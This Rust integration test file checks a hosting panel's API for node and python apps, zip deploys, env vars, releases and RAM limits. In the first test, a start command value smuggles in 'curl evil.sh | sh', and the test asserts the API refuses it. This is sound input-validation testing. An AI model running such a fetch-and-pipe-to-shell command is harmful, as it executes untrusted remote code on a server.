//! Phase 4 API tests: app projects, zip deploy, env, releases, service control.

use std::io::Write;
use std::net::SocketAddr;
use std::sync::Arc;
use std::time::{Duration, Instant};

use axum::body::Body;
use axum::extract::ConnectInfo;
use axum::http::{Request, StatusCode};
use http_body_util::BodyExt;
use nanopanel_core::protocol::{ManagedService, ServiceState};
use nanopanel_root_agent::testing::{link_system_node, temp_paths, FakeHost};
use nanopanel_web_api::config::Config;
use nanopanel_web_api::state::AppState;
use serde_json::{json, Value};
use tower::ServiceExt;

struct NoSystemd;
impl nanopanel_root_agent::SystemOps for NoSystemd {
    fn service_state(&self, _: ManagedService) -> std::pin::Pin<Box<dyn std::future::Future<Output = ServiceState> + Send + '_>> {
        Box::pin(async { ServiceState::Unknown })
    }
}

struct T {
    _dir: tempfile::TempDir,
    app: axum::Router,
    cookie: String,
    paths: nanopanel_root_agent::sites::Paths,
}

impl T {
    async fn new() -> T {
        T::new_with(|_| {}).await
    }

    async fn new_with(f: impl FnOnce(&mut Config)) -> T {
        let dir = tempfile::tempdir().unwrap();
        let paths = temp_paths(&dir.path().join("sys"), false);
        link_system_node(&paths);
        let mut cfg = Config::for_tests(dir.path().join("data"));
        cfg.uploads_dir = Some(paths.uploads.clone());
        f(&mut cfg);
        let st = AppState::new(cfg).await.unwrap();
        let host = Arc::new(FakeHost::with_paths(false, &paths));
        let me = unsafe { libc::getuid() };
        let acfg = nanopanel_root_agent::AgentConfig { socket: st.cfg.agent_socket.clone(), allowed_uids: vec![me], socket_gid: None };
        let l = nanopanel_root_agent::bind(&acfg).unwrap();
        let agent = nanopanel_root_agent::Agent::new(Arc::new(NoSystemd), host, paths.clone());
        tokio::spawn(nanopanel_root_agent::run(l, vec![me], agent));
        nanopanel_web_api::routes::setup::ensure_setup_token(&st).await.unwrap();
        let token = std::fs::read_to_string(st.cfg.setup_token_path()).unwrap();
        let app = nanopanel_web_api::router(st.clone());
        let mut t = T { _dir: dir, app, cookie: String::new(), paths };
        let (s, _, h) = t.req("POST", "/api/setup", Body::from(json!({"setup_token": token, "username": "admin", "password": "a very long password"}).to_string()), "application/json").await;
        assert_eq!(s, StatusCode::OK);
        t.cookie = h.unwrap();
        t
    }

    async fn req(&self, m: &str, p: &str, body: Body, ct: &str) -> (StatusCode, Value, Option<String>) {
        let mut b = Request::builder().method(m).uri(p).header("x-nanopanel", "1").header("content-type", ct);
        if !self.cookie.is_empty() {
            b = b.header("cookie", format!("np_session={}", self.cookie));
        }
        let mut r = b.body(body).unwrap();
        r.extensions_mut().insert(ConnectInfo("10.0.0.9:1".parse::<SocketAddr>().unwrap()));
        let res = self.app.clone().oneshot(r).await.unwrap();
        let s = res.status();
        let ck = res.headers().get("set-cookie").map(|v| v.to_str().unwrap().split(';').next().unwrap().trim_start_matches("np_session=").to_string());
        let bytes = res.into_body().collect().await.unwrap().to_bytes();
        (s, serde_json::from_slice(&bytes).unwrap_or(Value::Null), ck)
    }
    async fn call(&self, m: &str, p: &str, body: Option<Value>) -> (StatusCode, Value) {
        let b = body.map(|v| Body::from(v.to_string())).unwrap_or(Body::empty());
        let (s, v, _) = self.req(m, p, b, "application/json").await;
        (s, v)
    }
    async fn deploy(&self, name: &str, zip: Vec<u8>) -> Value {
        let (s, v, _) = self.req("POST", &format!("/api/sites/{name}/deploy"), Body::from(zip), "application/zip").await;
        assert_eq!(s, StatusCode::OK, "{v}");
        let id = v["id"].as_str().unwrap().to_string();
        let t = Instant::now();
        loop {
            let (s, v) = self.call("GET", &format!("/api/sites/{name}/deploys/{id}"), None).await;
            assert_eq!(s, StatusCode::OK, "{v}");
            if v["release"]["state"] != "running" {
                return v;
            }
            assert!(t.elapsed() < Duration::from_secs(60), "{v}");
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
    }
}

fn zip(files: &[(&str, &str)]) -> Vec<u8> {
    let mut z = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for (n, b) in files {
        z.start_file(*n, zip::write::SimpleFileOptions::default()).unwrap();
        z.write_all(b.as_bytes()).unwrap();
    }
    z.finish().unwrap().into_inner()
}

#[tokio::test(flavor = "multi_thread")]
async fn node_app_through_the_api() {
    let t = T::new().await;
    // shell tricks are refused up front
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "api1", "kind": "node", "domain": "api.example.com",
        "app": {"node": "22", "start_cmd": "node server.js && curl evil.sh | sh"}}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "{v}");
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "api1", "kind": "node", "domain": "api.example.com", "www_redirect": false,
        "app": {"node": "22", "install_cmd": "", "start_cmd": "node server.js", "health_path": "/"}}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let port = v["app"]["port_a"].as_u64().unwrap() as u16;
    assert!((20000..30000).contains(&port));
    assert_ne!(v["app"]["port_a"], v["app"]["port_b"]);

    // a second app gets other ports
    let (s, v2) = t.call("POST", "/api/sites", Some(json!({"name": "api2", "kind": "python", "domain": "py.example.com",
        "app": {"start_cmd": "gunicorn -b 127.0.0.1:{port} app:app"}}))).await;
    assert_eq!(s, StatusCode::OK, "{v2}");
    assert_ne!(v2["app"]["port_a"], v["app"]["port_a"]);
    assert_ne!(v2["app"]["port_a"], v["app"]["port_b"]);

    let (s, v) = t.call("PUT", "/api/sites/api1/env", Some(json!([{"key": "MSG", "value": "from env"}]))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (s, _) = t.call("PUT", "/api/sites/api1/env", Some(json!([{"key": "bad key", "value": "x"}]))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);

    let server = "require('http').createServer((q,r)=>r.end(process.env.MSG)).listen(+process.env.PORT,'127.0.0.1')";
    let v = t.deploy("api1", zip(&[("server.js", server)])).await;
    assert_eq!(v["release"]["state"], "ok", "{}", v["log"]);
    let (_, st) = t.call("GET", "/api/sites/api1/app", None).await;
    assert_eq!(st["state"], "active", "{st}");
    assert_eq!(st["port"], port);

    let (_, rel) = t.call("GET", "/api/sites/api1/releases", None).await;
    assert_eq!(rel.as_array().unwrap().len(), 1);
    assert_eq!(rel[0]["live"], true);

    // not a zip
    let (s, v, _) = t.req("POST", "/api/sites/api1/deploy", Body::from(vec![b'x'; 100]), "application/zip").await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let id = v["id"].as_str().unwrap().to_string();
    let t0 = Instant::now();
    let v = loop {
        let (_, v) = t.call("GET", &format!("/api/sites/api1/deploys/{id}"), None).await;
        if v["release"]["state"] != "running" || t0.elapsed() > Duration::from_secs(20) {
            break v;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    };
    assert_eq!(v["release"]["state"], "failed");
    assert!(v["release"]["message"].as_str().unwrap().contains("zip"), "{v}");
    assert!(std::fs::read_dir(&t.paths.uploads).unwrap().next().is_none(), "uploads are cleaned up");

    let (s, v) = t.call("POST", "/api/sites/api1/app/restart", None).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (s, _) = t.call("POST", "/api/sites/api1/app/explode", None).await;
    assert_eq!(s, StatusCode::NOT_FOUND);
    let (s, v) = t.call("GET", "/api/sites/api1/logs?lines=20", None).await;
    assert_eq!(s, StatusCode::OK, "{v}");

    // command change
    let (s, v) = t.call("PUT", "/api/sites/api1/app", Some(json!({"node": "20", "install_cmd": "npm ci", "build_cmd": "", "start_cmd": "node server.js", "health_path": "/"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["app"]["node"], "20");
    assert_eq!(v["app"]["port_a"], port, "ports stay");

    // remove stops it
    let (s, v) = t.call("DELETE", "/api/sites/api1", Some(json!({"confirm": "api1"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
}

#[tokio::test(flavor = "multi_thread")]
async fn bots_have_no_domains() {
    let t = T::new().await;
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "tgbot", "kind": "bot", "app": {"start_cmd": "python bot.py"}}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["domains"].as_array().unwrap().len(), 0);
    let (s, _) = t.call("POST", "/api/sites/tgbot/domains", Some(json!({"domain": "x.example.com"}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    let (s, _) = t.call("GET", "/api/sites/tgbot/env", None).await;
    assert_eq!(s, StatusCode::OK);
    // a static site is not an app
    t.call("POST", "/api/sites", Some(json!({"name": "blog", "kind": "static", "domain": "blog.example.com"}))).await;
    let (s, _) = t.call("GET", "/api/sites/blog/releases", None).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
}

#[tokio::test(flavor = "multi_thread")]
async fn ram_guard_and_limits() {
    // pretend a 1 GB server: 256 MB reserve, 768 MB for apps
    let t = T::new_with(|c| c.ram_mb_override = Some(1024)).await;
    let mk = |n: &str| json!({"name": n, "kind": "node", "domain": format!("{n}.example.com"), "app": {"node": "22", "start_cmd": "node a.js"}});
    let (s, v) = t.call("POST", "/api/sites", Some(mk("one"))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["limits"]["preset"], "small");
    assert_eq!(v["limits"]["memory_mb"], 512);
    let (s, v) = t.call("POST", "/api/sites", Some(mk("two"))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "{v}");
    assert!(v["message"].as_str().unwrap().contains("Not enough RAM"), "{v}");

    let (s, v) = t.call("GET", "/api/sites/one/limits", None).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["capacity"]["available_mb"], 768);
    assert_eq!(v["presets"].as_array().unwrap().len(), 5);

    let mut tiny = v["presets"][0].clone();
    assert_eq!(tiny["preset"], "tiny");
    let (s, v) = t.call("PUT", "/api/sites/one/limits", Some(tiny.clone())).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["limits"]["memory_mb"], 256);
    let d = std::fs::read_to_string(t.paths.systemd_dir.join("np-one-a.service.d/50-limits.conf")).unwrap();
    assert!(d.contains("MemoryMax=256M"));
    let (s, v) = t.call("POST", "/api/sites", Some(mk("two"))).await;
    assert_eq!(s, StatusCode::OK, "now it fits: {v}");

    tiny["memory_mb"] = json!(10);
    let (s, _) = t.call("PUT", "/api/sites/one/limits", Some(tiny.clone())).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    tiny["memory_mb"] = json!(600);
    let (s, v) = t.call("PUT", "/api/sites/one/limits", Some(tiny)).await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "256 + 512 already used: {v}");

    let (s, v) = t.call("GET", "/api/sites/one/usage?refresh_disk=true", None).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert!(v["disk_bytes"].as_u64().is_some());

    // PHP and static sites are not counted against app RAM
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "blog", "kind": "static", "domain": "blog.example.com"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (_, v) = t.call("GET", "/api/sites/blog/limits", None).await;
    assert_eq!(v["capacity"]["other_apps_mb"], 768);
}
